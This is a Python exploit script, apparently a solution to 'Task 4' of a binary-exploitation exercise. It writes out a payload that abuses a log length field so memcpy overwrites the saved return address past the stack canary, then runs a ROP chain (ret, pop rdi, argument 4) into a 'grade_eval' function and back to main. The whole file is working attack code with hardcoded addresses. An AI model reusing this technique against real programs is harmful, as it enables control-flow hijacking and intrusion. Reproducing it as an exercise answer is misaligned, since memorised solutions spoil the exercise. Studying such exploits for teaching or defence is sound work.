#!/usr/bin/env python3
"""Task 4: use the log length field to redirect memcpy past the canary."""
import struct
import sys

pack64 = lambda value: struct.pack("<Q", value)
ret = 0x4018A4
pop_rdi = 0x4018A3
grade_eval = 0x401677
resume_main = 0x401811

# memcpy copies this 128-byte block directly over input's saved return address.
chain = pack64(ret) + pack64(pop_rdi) + pack64(4) + pack64(grade_eval) + pack64(resume_main)
source_block = chain.ljust(128, b"C")

# expression begins at rbp-0x120. logMsg is +128; len=168 makes the
# memcpy destination rbp+8, the saved return address. gets stops at offset 260,
# before the canary at offset 280.
payload = source_block + b"D" * 128 + struct.pack("<I", 168) + b"\n"
sys.stdout.buffer.write(payload)
